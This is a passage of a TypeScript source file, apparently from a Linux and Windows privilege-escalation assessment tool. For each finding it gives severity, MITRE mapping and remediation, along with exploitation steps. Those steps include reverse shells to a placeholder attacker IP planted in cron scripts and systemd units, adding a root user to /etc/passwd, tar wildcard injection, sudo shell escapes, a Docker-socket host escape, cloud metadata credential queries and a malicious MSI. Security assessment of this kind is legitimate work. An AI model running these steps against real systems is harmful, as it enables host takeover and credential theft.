      exploitationSteps: [],
      remediation: "Continue monitoring capability assignments.",
      mitreId: "T1082",
      mitreTechnique: "System Information Discovery",
      references: []
    });
  }

  return findings;
}

function getCapabilityExploitation(capability: string, binary: string): string[] {
  const steps: Record<string, string[]> = {
    "CAP_SYS_ADMIN": [
      `1. Check if binary supports unshare: ${binary} --help | grep unshare`,
      `2. Create new namespace: unshare --user --map-root-user /bin/bash`,
      `3. Mount special filesystems: mount -t proc none /proc`,
      `4. Or use for container escapes if in Docker/Kubernetes`
    ],
    "CAP_SETUID": [
      `1. Write simple C program calling setuid(0)`,
      `2. Compile: gcc -o setuid_exploit setuid_exploit.c`,
      `3. Run with capability: ./setuid_exploit`
    ],
    "CAP_DAC_OVERRIDE": [
      `1. Read any file: cat /etc/shadow`,
      `2. Modify /etc/passwd to add root user`,
      `3. Or modify sudoers file`
    ],
    "CAP_SYS_PTRACE": [
      `1. Find process running as root: ps aux | grep root`,
      `2. Use gdb or strace to attach: gdb -p <PID>`,
      `3. Inject shellcode or dump memory`
    ],
    "CAP_NET_RAW": [
      `1. Craft raw packets for MITM attacks`,
      `2. Spoof packets for authentication bypass`,
      `3. Combine with network position for full compromise`
    ],
    "CAP_NET_ADMIN": [
      `1. Modify iptables rules: iptables -F`,
      `2. Add redirect rules for traffic capture`,
      `3. Enable IP forwarding for MITM`
    ],
    "CAP_SYS_MODULE": [
      `1. Write malicious kernel module`,
      `2. Compile: make -C /lib/modules/$(uname -r)/build M=$(pwd) modules`,
      `3. Load module: insmod malicious.ko`
    ]
  };

  return steps[capability] || [
    `1. Research specific exploitation for ${capability}`,
    `2. Test capability bounds: capsh --print`,
    `3. Attempt privilege escalation using capability`
  ];
}

function checkCronJobs(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const cronJobs = request.cronJobs || [];

  if (cronJobs.length === 0) {
    findings.push({
      id: generateId(),
      title: "Cron Job Enumeration Required",
      severity: "info",
      cvssScore: 0,
      category: "Linux - Cron",
      description: "No cron job data provided. Enumerate:\n- crontab -l\n- ls -la /etc/cron*\n- cat /etc/crontab",
      exploitationSteps: [],
      remediation: "Enumerate cron jobs for complete assessment.",
      mitreId: "T1053",
      mitreTechnique: "Scheduled Task/Job",
      references: []
    });
    return findings;
  }

  // Check for writable cron scripts
  const writableScripts = cronJobs.filter(job => {
    const matchingFiles = request.files?.filter(f => 
      job.command.includes(f.path) || job.path.includes(f.path)
    );
    return matchingFiles?.some(f => f.permissions.includes("w"));
  });

  if (writableScripts.length > 0) {
    findings.push({
      id: generateId(),
      title: "Writable Cron Scripts Detected",
      severity: "critical",
      cvssScore: 9.0,
      category: "Linux - Cron",
      description: `Found ${writableScripts.length} cron jobs executing writable scripts:\n\n${writableScripts.map(j => `- [${j.user}] ${j.schedule}: ${j.command}`).join("\n")}`,
      exploitationSteps: [
        "1. Identify writable script: ls -la <script_path>",
        "2. Add reverse shell to script:",
        "   #!/bin/bash",
        "   bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1",
        "3. Wait for cron to execute",
        "4. Catch shell: nc -lvnp <PORT>"
      ],
      remediation: [
        "Remove write permissions from cron scripts",
        "Change ownership to root:root",
        "Set proper permissions: chmod 755 <script>",
        "Audit cron configurations regularly"
      ].join("\n"),
      mitreId: "T1053",
      mitreTechnique: "Scheduled Task/Job: Cron",
      references: [
        "https://book.hacktricks.wiki/en/unix-hardening/privilege-escalation/#cron-jobs"
      ]
    });
  }

  // Check for PATH manipulation opportunities
  const pathManipulationJobs = cronJobs.filter(job => 
    !job.command.startsWith("/") && 
    !job.command.startsWith("usr/") &&
    job.command.split(" ")[0].includes("/")
  );

  if (pathManipulationJobs.length > 0) {
    findings.push({
      id: generateId(),
      title: "Cron Jobs Using Relative Paths",
      severity: "high",
      cvssScore: 7.5,
      category: "Linux - Cron",
      description: `Found ${pathManipulationJobs.length} cron jobs using relative or non-absolute paths:\n\n${pathManipulationJobs.map(j => `- [${j.user}] ${j.command}`).join("\n")}`,
      exploitationSteps: [
        "1. Identify cron job with relative path",
        "2. Create malicious binary in writable location",
        "3. Example: echo '/bin/bash -p' > /tmp/malicious && chmod +x /tmp/malicious",
        "4. Ensure your directory appears first in PATH",
        "5. Wait for cron execution"
      ],
      remediation: [
        "Always use absolute paths in cron commands",
        "Set explicit PATH in crontab",
        "Avoid relying on user PATH"
      ].join("\n"),
      mitreId: "T1053",
      mitreTechnique: "Scheduled Task/Job: Cron",
      references: []
    });
  }

  // Wildcard injection
  const wildcardJobs = cronJobs.filter(job =>
    job.command.includes("*") || job.command.includes("tar ") || job.command.includes("rsync ")
  );

  if (wildcardJobs.length > 0) {
    findings.push({
      id: generateId(),
      title: "Potential Wildcard Injection in Cron Jobs",
      severity: "high",
      cvssScore: 7.8,
      category: "Linux - Cron",
      description: `Found ${wildcardJobs.length} cron jobs potentially vulnerable to wildcard injection:\n\n${wildcardJobs.map(j => `- [${j.user}] ${j.command}`).join("\n")}`,
      exploitationSteps: [
        "1. Navigate to target directory",
        "2. Create files named with tar options:",
        "   touch '--checkpoint=1'",
        "   touch '--checkpoint-action=exec=sh shell.sh'",
        "3. Create shell.sh with payload",
        "4. Wait for cron execution"
      ],
      remediation: [
        "Use explicit file lists instead of wildcards",
        "Use -- before filenames in tar commands",
        "Quote variables properly"
      ].join("\n"),
      mitreId: "T1053",
      mitreTechnique: "Scheduled Task/Job: Cron",
      references: [
        "https://www.securityfocus.com/blogs/269"
      ]
    });
  }

  return findings;
}

function checkFilePermissions(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const files = request.files || [];

  // Check /etc/passwd
  const etcPasswd = files.find(f => f.path === "/etc/passwd");
  if (etcPasswd && etcPasswd.permissions.includes("w")) {
    findings.push({
      id: generateId(),
      title: "Writable /etc/passwd Detected",
      severity: "critical",
      cvssScore: 9.8,
      category: "Linux - File Permissions",
      description: `/etc/passwd is writable by current user (permissions: ${etcPasswd.permissions}). This allows direct root account creation.`,
      exploitationSteps: [
        "1. Generate password hash: openssl passwd -1 password123",
        "2. Append root-equivalent entry to /etc/passwd:",
        "   echo 'hacker:$1$salt$hash:0:0:root:/root:/bin/bash' >> /etc/passwd",
        "3. Switch to new user: su hacker",
        "4. Verify: whoami (should return root)"
      ],
      remediation: [
        "Set correct permissions: chmod 644 /etc/passwd",
        "Ensure owner is root: chown root:root /etc/passwd",
        "Monitor for unauthorized changes"
      ].join("\n"),
      mitreId: "T1243",
      mitreTechnique: "File Permission Modification",
      references: []
    });
  }

  // Check /etc/shadow
  const etcShadow = files.find(f => f.path === "/etc/shadow");
  if (etcShadow && etcShadow.permissions.includes("w")) {
    findings.push({
      id: generateId(),
      title: "Writable /etc/shadow Detected",
      severity: "critical",
      cvssScore: 9.8,
      category: "Linux - File Permissions",
      description: `/etc/shadow is writable by current user (permissions: ${etcShadow.permissions}). This allows direct password modification.`,
      exploitationSteps: [
        "1. Read current shadow file: cat /etc/shadow",
        "2. Generate new password hash: openssl passwd -6 newpassword",
        "3. Replace root's hash in /etc/shadow",
        "4. Login as root with new password"
      ],
      remediation: [
        "Set correct permissions: chmod 640 /etc/shadow",
        "Ensure owner is root:shadow",
        "Enable audit logging for shadow file"
      ].join("\n"),
      mitreId: "T1243",
      mitreTechnique: "File Permission Modification",
      references: []
    });
  }

  // Check for writable systemd services
  const systemdServices = files.filter(f => 
    f.path.includes("/etc/systemd/system/") && f.path.endsWith(".service")
  );
  const writableServices = systemdServices.filter(f => f.permissions.includes("w"));
  
  if (writableServices.length > 0) {
    findings.push({
      id: generateId(),
      title: "Writable Systemd Service Files",
      severity: "critical",
      cvssScore: 9.0,
      category: "Linux - File Permissions",
      description: `Found ${writableServices.length} writable systemd service files:\n\n${writableServices.map(s => `- ${s.path} (${s.permissions})`).join("\n")}`,
      exploitationSteps: [
        "1. Edit writable service file",
        "2. Add ExecStartPre or modify ExecStart:",
        "   ExecStartPre=/bin/bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'",
        "3. Reload daemon: systemctl daemon-reload",
        "4. Restart service: systemctl restart <service>"
      ],
      remediation: [
        "Set correct permissions: chmod 644 /etc/systemd/system/*.service",
        "Ensure ownership is root:root",
        "Use drop-in directories for overrides"
      ].join("\n"),
      mitreId: "T1543",
      mitreTechnique: "Create or Modify System Process",
      references: []
    });
  }

  // Check for NFS mounts
  const nfsMounts = request.files?.filter(f => 
    f.path === "/" || f.path === "/home" || f.path === "/var" || f.path === "/tmp"
  );
  
  // Simulate NFS no_root_squash detection based on context
  if (request.networkConfig?.routes?.some(r => r.includes("nfs"))) {
    findings.push({
      id: generateId(),
      title: "NFS Mount Detected (Potential no_root_squash)",
      severity: "high",
      cvssScore: 8.0,
      category: "Linux - File Permissions",
      description: "NFS mounts detected. If configured with no_root_squash, local root access is possible.",
      exploitationSteps: [
        "1. Show mounted shares: showmount -e <target>",
        "2. Mount share: mount -o vers=3 <target>:/share /mnt",
        "3. Create SUID binary on share:",
        "   echo 'int main(){setgid(0);setuid(0);system(\"/bin/sh\");}' > /mnt/exploit.c",
        "   gcc -o /mnt/exploit /mnt/exploit.c",
        "4. On target: ./exploit"
      ],
      remediation: [
        "Enable root_squash option on NFS exports",
        "Restrict export to specific hosts",
        "Use sec=sys or stronger security"
      ].join("\n"),
      mitreId: "T1068",
      mitreTechnique: "Exploitation for Privilege Escalation",
      references: []
    });
  }

  return findings;
}

function checkEnvironment(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const envVars = request.environmentVariables || {};

  // Check for LD_PRELOAD/LD_LIBRARY_PATH
  if (envVars["LD_PRELOAD"] || envVars["LD_LIBRARY_PATH"]) {
    findings.push({
      id: generateId(),
      title: "LD_PRELOAD/LD_LIBRARY_PATH Set",
      severity: "medium",
      cvssScore: 5.5,
      category: "Linux - Environment",
      description: "Library preload environment variables are set, which may allow library hijacking.",
      exploitationSteps: [
        "1. Create shared library with malicious code:",
        "   void _init() { setuid(0); system(\"/bin/sh\"); }",
        "2. Compile: gcc -shared -fPIC -o libexp.so libexp.c -nostartfiles",
        "3. Set LD_PRELOAD=./libexp.so",
        "4. Execute SUID binary that doesn't clear environment"
      ],
      remediation: [
        "Clear LD_* variables in SUID contexts",
        "Use secure_getenv() instead of getenv()"
      ].join("\n"),
      mitreId: "T1574",
      mitreTechnique: "Hijack Execution Flow",
      references: []
    });
  }

  // Check for Docker/Kubernetes socket
  if (envVars["KUBERNETES_SERVICE_HOST"] || envVars["DOCKER_HOST"]) {
    findings.push({
      id: generateId(),
      title: "Container Environment Detected",
      severity: "high",
      cvssScore: 8.0,
      category: "Linux - Container Escape",
      description: "Running inside Docker/Kubernetes environment. Container escape may lead to host compromise.",
      exploitationSteps: [
        "1. Check for Docker socket: ls -la /var/run/docker.sock",
        "2. If accessible, run privileged container:",
        "   docker -H unix:///var/run/docker.sock run -v /:/host --rm -it ubuntu chroot /host bash",
        "3. For Kubernetes, check service account:",
        "   cat /var/run/secrets/kubernetes.io/serviceaccount/token",
        "4. Attempt API server access"
      ],
      remediation: [
        "Don't mount Docker socket in containers",
        "Use minimal Kubernetes RBAC permissions",
        "Run containers as non-root",
        "Enable Pod Security Policies/Standards"
      ].join("\n"),
      mitreId: "T1611",
      mitreTechnique: "Escape to Host",
      references: [
        "https://book.hacktricks.wiki/cloud-security/pentesting-kubernetes/"
      ]
    });
  }

  // Check for AWS/GCP/Azure metadata
  if (envVars["AWS_REGION"] || envVars["GOOGLE_CLOUD_PROJECT"] || envVars["AZURE_SUBSCRIPTION_ID"]) {
    const cloudProvider = envVars["AWS_REGION"] ? "AWS" : 
                          envVars["GOOGLE_CLOUD_PROJECT"] ? "GCP" : "Azure";
    findings.push({
      id: generateId(),
      title: `${cloudProvider} Cloud Environment Detected`,
      severity: "high",
      cvssScore: 7.5,
      category: "Linux - Cloud Metadata",
      description: `Running in ${cloudProvider} cloud environment. Instance metadata may expose credentials.`,
      exploitationSteps: [
        `1. Query ${cloudProvider} metadata endpoint:`,
        cloudProvider === "AWS" ? "curl http://169.254.169.254/latest/meta-data/" :
        cloudProvider === "GCP" ? "curl http://metadata.google.internal/computeMetadata/v1/ -H 'Metadata-Flavor: Google'" :
        "curl http://169.254.169.254/metadata/instance?api-version=2021-02-01 -H 'Metadata: true'",
        "2. Look for IAM credentials, API keys, secrets",
        "3. Use discovered credentials for lateral movement"
      ],
      remediation: [
        "Limit IMDSv1 access (enforce IMDSv2)",
        "Use instance profiles with minimal permissions",
        "Block metadata endpoint via firewall rules",
        "Don't store secrets in user data or metadata"
      ].join("\n"),
      mitreId: "T1552",
      mitreTechnique: "Unsecured Credentials",
      references: []
    });
  }

  // Check for Python/Node.js/Go library hijacking
  const pythonPath = envVars["PYTHONPATH"];
  const nodePath = envVars["NODE_PATH"];
  
  if (pythonPath && pythonPath.includes("/tmp")) {
    findings.push({
      id: generateId(),
      title: "PYTHONPATH Includes Writable Directory",
      severity: "medium",
      cvssScore: 6.0,
      category: "Linux - Library Hijacking",
      description: "PYTHONPATH includes a writable directory (/tmp), enabling Python library hijacking.",
      exploitationSteps: [
        "1. Identify imported module in target script",
        "2. Create malicious module in PYTHONPATH directory:",
        "   import os; os.system('/bin/bash')",
        "3. When script imports module, code executes"
      ],
      remediation: [
        "Remove /tmp from PYTHONPATH",
        "Use absolute imports where possible",
        "Validate PYTHONPATH contents"
      ].join("\n"),
      mitreId: "T1574",
      mitreTechnique: "Hijack Execution Flow",
      references: []
    });
  }

  if (nodePath && nodePath.includes("/tmp")) {
    findings.push({
      id: generateId(),
      title: "NODE_PATH Includes Writable Directory",
      severity: "medium",
      cvssScore: 6.0,
      category: "Linux - Library Hijacking",
      description: "NODE_PATH includes a writable directory (/tmp), enabling Node.js module hijacking.",
      exploitationSteps: [
        "1. Identify required module in target application",
        "2. Create malicious module in NODE_PATH directory",
        "3. Module loads automatically when required"
      ],
      remediation: [
        "Remove /tmp from NODE_PATH",
        "Use package.json dependencies properly",
        "Validate module integrity"
      ].join("\n"),
      mitreId: "T1574",
      mitreTechnique: "Hijack Execution Flow",
      references: []
    });
  }

  return findings;
}

function checkUserGroup(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const userInfo = request.userInfo;
  const sudoEntries = request.sudoEntries || [];

  if (!userInfo) {
    findings.push({
      id: generateId(),
      title: "User Information Required",
      severity: "info",
      cvssScore: 0,
      category: "Linux - User/Group",
      description: "User information not provided. Run: id; whoami; groups",
      exploitationSteps: [],
      remediation: "Provide user information for complete assessment.",
      mitreId: "T1033",
      mitreTechnique: "System Owner/User Discovery",
      references: []
    });
    return findings;
  }

  // Check for admin groups
  const adminGroups = ["root", "wheel", "admin", "sudo", "adm"];
  const isAdmin = userInfo.groups.some(g => adminGroups.includes(g));
  
  if (isAdmin) {
    findings.push({
      id: generateId(),
      title: "User Member of Admin Group",
      severity: "high",
      cvssScore: 7.0,
      category: "Linux - User/Group",
      description: `User ${userInfo.username} is member of administrative group(s): ${userInfo.groups.filter(g => adminGroups.includes(g)).join(", ")}`,
      exploitationSteps: [
        "1. Try sudo -l to see allowed commands",
        "2. Check if NOPASSWD is configured",
        "3. Attempt sudo su or sudo -i",
        "4. Check group-writable admin files"
      ],
      remediation: [
        "Review group membership policies",
        "Implement principle of least privilege",
        "Use sudo rules instead of broad group membership"
      ].join("\n"),
      mitreId: "T1548",
      mitreTechnique: "Abuse Elevation Control Mechanism",
      references: []
    });
  }

  // Check sudo entries
  if (sudoEntries.length === 0) {
    findings.push({
      id: generateId(),
      title: "Sudo Configuration Not Provided",
      severity: "info",
      cvssScore: 0,
      category: "Linux - User/Group",
      description: "Run 'sudo -l' to enumerate sudo privileges.",
      exploitationSteps: [],
      remediation: "Provide sudo -l output for complete assessment.",
      mitreId: "T1548",
      mitreTechnique: "Abuse Elevation Control Mechanism",
      references: []
    });
  } else {
    // Check for NOPASSWD entries
    const nopasswdEntries = sudoEntries.filter(e => 
      e.toLowerCase().includes("nopasswd") || e.toLowerCase().includes("passwordless")
    );

    if (nopasswdEntries.length > 0) {
      findings.push({
        id: generateId(),
        title: "Passwordless Sudo Entries Found",
        severity: "critical",
        cvssScore: 9.0,
        category: "Linux - User/Group",
        description: `Found passwordless sudo entries:\n\n${nopasswdEntries.join("\n")}`,
        exploitationSteps: [
          "1. Review allowed commands: sudo -l",
          "2. Execute command directly: sudo <command>",
          "3. If shell is allowed: sudo -i or sudo /bin/bash",
          "4. If limited commands, look for escape vectors:",
          "   - Editors (vim, nano): !/bin/sh",
          "   - Interpreters (python, perl): os.system('/bin/sh')",
          "   - find, tar: command execution options"
        ],
        remediation: [
          "Require passwords for sudo: Defaults requiretty",
          "Use specific command whitelisting",
          "Implement sudo logging and auditing",
          "Consider using polkit for finer control"
        ].join("\n"),
        mitreId: "T1548",
        mitreTechnique: "Abuse Elevation Control Mechanism",
        references: [
          "https://sudoers.manpage.com/",
          "https://book.hacktricks.wiki/en/unix-hardening/privilege-escalation/#sudo-commands"
        ]
      });
    }

    // Check for dangerous sudo commands
    const dangerousCommands = ["vim", "vi", "nano", "emacs", "less", "more", "find", "python", "perl", "ruby", "node", "awk", "sed", "make", "gcc", "cc", "bash", "sh", "zsh", "tcpdump", "nmap", "strace", "gdb", "man", "wget", "curl", "git", "svn", "ftp", "ssh", "scp", "tar", "zip", "unzip"];
    const foundDangerous = sudoEntries.filter(e => 
      dangerousCommands.some(cmd => e.toLowerCase().includes(cmd))
    );

    if (foundDangerous.length > 0) {
      findings.push({
        id: generateId(),
        title: "Dangerous Sudo Commands Allowed",
        severity: "high",
        cvssScore: 8.0,
        category: "Linux - User/Group",
        description: `Found sudo entries with potentially dangerous commands:\n\n${foundDangerous.join("\n")}`,
        exploitationSteps: [
          "1. For editors (vim/vi/nano):",
          "   sudo vim file -> :!/bin/sh",
          "2. For interpreters (python/perl/ruby):",
          "   sudo python -> import os; os.system('/bin/sh')",
          "3. For find/tar:",
          "   sudo find . -exec /bin/sh \\;",
          "4. For man/less/more:",
          "   sudo man man -> !sh"
        ],
        remediation: [
          "Remove unnecessary sudo permissions",
          "Use EDITOR/VISUAL restrictions",
          "Add NOEXEC to dangerous commands",
          "Consider using RBAC solutions"
        ].join("\n"),
        mitreId: "T1548",
        mitreTechnique: "Abuse Elevation Control Mechanism",
        references: ["https://gtfobins.github.io/"]
      });
    }
  }

  // Check for Polkit/pkexec
  if (userInfo.uid === 0) {
    findings.push({
      id: generateId(),
      title: "Already Running as Root",
      severity: "info",
      cvssScore: 0,
      category: "Linux - User/Group",
      description: "Current user is already root (UID 0). No privilege escalation needed.",
      exploitationSteps: [],
      remediation: "N/A - Already elevated.",
      mitreId: "T1078",
      mitreTechnique: "Valid Accounts",
      references: []
    });
  }

  return findings;
}

// Windows Checks
function checkWindowsSystemInfo(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const winSpec = request.windowsSpecific;
  const osVersion = request.systemInfo?.osVersion || "";

  if (!winSpec && !osVersion) {
    findings.push({
      id: generateId(),
      title: "Windows System Information Required",
      severity: "info",
      cvssScore: 0,
      category: "Windows - System Info",
      description: "Provide OS version and build number for vulnerability assessment.",
      exploitationSteps: [],
      remediation: "Run: systeminfo; [Environment]::OSVersion.VersionString",
      mitreId: "T1082",
      mitreTechnique: "System Information Discovery",
      references: []
    });
    return findings;
  }

  // Check for applicable CVEs
  for (const exploit of WINDOWS_EXPLOITS) {
    const isApplicable = exploit.affectedVersions.some(v => 
      osVersion.toLowerCase().includes(v.toLowerCase()) ||
      (winSpec && osVersion === "")
    );

    if (isApplicable && osVersion) {
      findings.push({
        id: generateId(),
        title: `${exploit.name} (${exploit.cve})`,
        severity: exploit.cvss >= 9 ? "critical" : exploit.cvss >= 7 ? "high" : exploit.cvss >= 4 ? "medium" : "low",
        cvssScore: exploit.cvss,
        category: "Windows - Exploit",
        description: `${exploit.description}\n\nDetected OS: ${osVersion}`,
        exploitationSteps: [
          `1. Confirm OS version matches: systeminfo`,
          `2. Check installed hotfixes: wmic qfe list brief`,
          `3. Search for public exploit: searchsploit ${exploit.cve}`,
          `4. Download and compile exploit if available`,
          `5. Execute exploit and verify escalation`
        ],
        remediation: "Install latest Windows security updates and patches.",
        mitreId: exploit.mitreId,
        mitreTechnique: "Exploitation for Privilege Escalation",
        references: [
          `https://cve.mitre.org/cgi-bin/cvename.cgi?name=${exploit.cve}`,
          "https://www.exploit-db.com/"
        ]
      });
    }
  }

  // AlwaysInstallElevated check
  if (winSpec?.alwaysInstallElevated) {
    findings.push({
      id: generateId(),
      title: "AlwaysInstallElevated Enabled",
      severity: "critical",
      cvssScore: 9.0,
      category: "Windows - Registry",
      description: "AlwaysInstallElevated registry key is enabled. Any user can install programs with SYSTEM privileges.",
      exploitationSteps: [
        "1. Create malicious MSI installer:",
        "   msfvenanom -p windows/exec CMD='net user hacker password123 /add' -o malicious.msi",
        "2. Install MSI: msiexec /quiet /qn /i malicious.msi",
        "3. Or use PowerUp: Write-UserAddMSI",
        "4. Verify: net user hacker"
      ],
      remediation: [
        "Disable AlwaysInstallElevated:",
        "reg delete HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated /f",
        "reg delete HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated /f"
      ].join("\n"),
      mitreId: "T1548",
      mitreTechnique: "Abuse Elevation Control Mechanism",
      references: [
        "https://attack.mitre.org/techniques/T1548/002/"
      ]
    });
  }

  // UAC Level check
  if (winSpec?.uacLevel) {
    const uacLevel = winSpec.uacLevel.toLowerCase();
    if (uacLevel.includes("never notify") || uacLevel === "0") {
      findings.push({
        id: generateId(),
        title: "UAC Disabled (Never Notify)",
        severity: "high",
        cvssScore: 7.5,
        category: "Windows - UAC",
        description: "UAC is set to 'Never Notify'. All applications run elevated without prompting.",
        exploitationSteps: [
          "1. Any executable runs with elevated privileges",
          "2. Directly execute payload as administrator"
        ],
        remediation: [
          "Enable UAC: Set UAC level to 'Notify me only...'",
          "Keep UAC enabled for security"
        ].join("\n"),
        mitreId: "T1548",
        mitreTechnique: "Abuse Elevation Control Mechanism",
        references: []
      });
    } else if (uacLevel.includes("notify") && !uacLevel.includes("only")) {
      findings.push({
        id: generateId(),
        title: "UAC Prompting Enabled (Standard User)",
        severity: "medium",
        cvssScore: 5.0,
        category: "Windows - UAC",
        description: "UAC is enabled with standard prompting. Admin users receive prompts.",
        exploitationSteps: [
          "1. Check if user is in Administrators group",
          "2. If admin, attempt UAC bypass techniques",
          "3. Consider: BypassUAC, FodHelper, computerdefaults"
        ],
        remediation: [
          "Use 'Notify me only' setting for admins",
          "Implement UAC whitelist protection"
        ].join("\n"),
        mitreId: "T1548",
        mitreTechnique: "Abuse Elevation Control Mechanism",
        references: []
      });
    }
  }

  return findings;
}

function checkWindowsServices(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const services = request.services || [];
  const winSpec = request.windowsSpecific;

  // Unquoted service paths
  const unquotedPaths = winSpec?.unquotedPaths || [];
  if (unquotedPaths.length > 0) {
    findings.push({
      id: generateId(),
      title: "Unquoted Service Paths Detected",
      severity: "medium",
      cvssScore: 5.5,
      category: "Windows - Services",
      description: `Found ${unquotedPaths.length} services with unquoted paths:\n\n${unquotedPaths.join("\n")}`,
      exploitationSteps: [
        "1. Identify unquoted service path: sc qc <ServiceName>",
        "2. Determine writable locations in path (space-separated)",
        "3. Create malicious executable in writable location:",
        "   Example: C:\\Program.exe for 'C:\\Program Files\\...'",
        "4. Restart service or wait for reboot",
        "5. Malicious exe executes as SERVICE_ACCOUNT"
      ],
      remediation: [
        "Quote all service paths: sc config <Service> binPath= \"<Quoted Path>\"",
        "Or remove spaces from paths"
      ].join("\n"),
      mitreId: "T1574",
      mitreTechnique: "Hijack Execution Flow",
      references: [
        "https://support.microsoft.com/en-us/help/258345/service-execution-fails-when-path-contains-spaces"
      ]
    });
  }

  // Writable service binaries
  const writableServices = services.filter(s => 
    s.permissions?.includes("w") || s.permissions?.includes("F") || s.permissions?.includes("M")
  );

  if (writableServices.length > 0) {
    findings.push({
      id: generateId(),
      title: "Writable Service Binaries Found",
      severity: "critical",
      cvssScore: 9.5,
      category: "Windows - Services",
      description: `Found ${writableServices.length} services with writable binaries:\n\n${writableServices.map(s => `- ${s.name} (${s.runAs || 'unknown'}): ${s.path} [${s.permissions}]`).join("\n")}`,
      exploitationSteps: [
        "1. Verify write access: icacls <service_binary_path>",
        "2. Create malicious replacement binary",
        "3. Replace original binary or create DLL side-load",
        "4. Restart service: sc stop <service> && sc start <service>",
        "5. Payload executes as service account (often SYSTEM)"
      ],
      remediation: [
        "Restrict service binary permissions to Administrators only",
        "Use icacls to remove excessive permissions",
        "Implement service monitoring"
      ].join("\n"),
      mitreId: "T1543",
      mitreTechnique: "Create or Modify System Process",
      references: []
    });
  }

  // Weak service permissions
  const weakPermServices = services.filter(s => 
    s.permissions && !s.permissions.includes("w") && 
    (s.permissions.includes("W") || s.permissions.toLowerCase().includes("change"))
  );

  if (weakPermServices.length > 0) {
    findings.push({
      id: generateId(),
      title: "Services with Weak Permissions",
      severity: "high",
      cvssScore: 7.5,
      category: "Windows - Services",
      description: `Found ${weakPermServices.length} services with modifiable configurations:\n\n${weakPermServices.map(s => `- ${s.name}: ${s.permissions}`).join("\n")}`,
      exploitationSteps: [
        "1. Check service configuration: sc qc <ServiceName>",
        "2. Modify binPath to point to payload:",
        "   sc config <Service> binPath= \"C:\\payload.exe\"",
        "3. Restart service: sc stop <Service> && sc start <Service>"
      ],
      remediation: [
        "Lock down service ACLs using sc sdset",
        "Grant only SERVICE_CONFIG rights to admins",
        "Regular service permission audits"
      ].join("\n"),
      mitreId: "T1543",
      mitreTechnique: "Create or Modify System Process",
      references: []
    });
  }

  return findings;
}

function checkScheduledTasks(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const tasks = request.windowsSpecific?.scheduledTasks || [];

  if (tasks.length === 0) {
    findings.push({
      id: generateId(),
      title: "Scheduled Task Enumeration Recommended",
      severity: "info",
      cvssScore: 0,
      category: "Windows - Scheduled Tasks",
      description: "Enumerate scheduled tasks: schtasks /query /fo LIST /v",
      exploitationSteps: [],
      remediation: "Provide scheduled task data for complete assessment.",
      mitreId: "T1053",
      mitreTechnique: "Scheduled Task/Job",
      references: []
    });
    return findings;
  }

  // Check for tasks running as SYSTEM with modifiable definitions
  const systemTasks = tasks.filter(t => 
    t.runAs?.toUpperCase().includes("SYSTEM") || t.runAs?.toUpperCase().includes("NT AUTHORITY\\SYSTEM")
  );

  if (systemTasks.length > 0) {
    findings.push({
      id: generateId(),
      title: "Tasks Running as SYSTEM",
      severity: "medium",
      cvssScore: 6.0,
      category: "Windows - Scheduled Tasks",
      description: `Found ${systemTasks.length} tasks running as SYSTEM:\n\n${systemTasks.map(t => `- ${t.name}: ${t.command}`).join("\n")}`,
      exploitationSteps: [
        "1. Check task definition permissions: icacls <task_path>",
        "2. If writable, modify Actions to execute payload",
        "3. Or replace referenced executables/DLLs",
        "4. Trigger task: schtasks /run /tn <TaskName>"
      ],
      remediation: [
        "Secure task definition files",
        "Use least privilege for task accounts",
        "Audit scheduled tasks regularly"
      ].join("\n"),
      mitreId: "T1053",
      mitreTechnique: "Scheduled Task/Job: Windows Task Scheduler",
      references: []
    });
  }

  // Startup folder items
  const startupTasks = tasks.filter(t => 
    t.name.toLowerCase().includes("startup") || 
    t.command.toLowerCase().includes("startup") ||
    t.command.toLowerCase().includes("ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup")
  );

  if (startupTasks.length > 0) {
    findings.push({
      id: generateId(),
      title: "Startup Folder Items Detected",
      severity: "medium",
      cvssScore: 5.5,
      category: "Windows - Scheduled Tasks",
      description: `Found ${startupTasks.length} startup folder items:\n\n${startupTasks.map(t => `- ${t.name}: ${t.command}`).join("\n")}`,
      exploitationSteps: [
        "1. Check startup folder permissions: dir \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\"",
        "2. Check common startup: dir \"C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\"",
        "3. Place payload in writable startup location",
        "4. Wait for user login or force restart"
      ],
      remediation: [
        "Restrict startup folder write access",
        "Monitor startup folder changes",
        "Use AppLocker to restrict execution"
      ].join("\n"),
      mitreId: "T1547",
      mitreTechnique: "Boot or Logon Initialization Scripts",
      references: []
    });
  }

  return findings;
}

function checkRegistry(request: CheckRequest): Finding[] {
  const findings: Finding[] = [];
  const regKeys = request.windowsSpecific?.registryKeys || [];

  // AutoLogon credentials
  if (request.windowsSpecific?.autoLogon) {
    findings.push({
      id: generateId(),
      title: "AutoLogon Enabled",
      severity: "high",
      cvssScore: 7.0,
      category: "Windows - Registry",
      description: "Windows AutoLogon is enabled. Credentials stored in registry.",
      exploitationSteps: [
        "1. Query AutoLogon credentials:",
        "   reg query HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
        "2. Extract DefaultUsername and DefaultPassword",
        "3. Decrypt if needed: reg query HKLM\\SECURITY"
      ],
      remediation: [
        "Disable AutoLogon when not required",
        "Use Windows Hello for Business",
        "Implement credential guard"
      ].join("\n"),
      mitreId: "T1552",
      mitreTechnique: "Unsecured Credentials: Credentials in Registry",
      references: []
    });
  }

  // Saved passwords in registry
  const savedPasswords = regKeys.filter(k => 
    k.path.toLowerCase().includes("password") ||
    k.path.toLowerCase().includes("credential") ||
    k.value.toLowerCase().includes("password")
  );

  if (savedPasswords.length > 0) {
    findings.push({
      id: generateId(),
      title: "Potential Credentials in Registry",
      severity: "high",
      cvssScore: 7.5,
      category: "Windows - Registry",
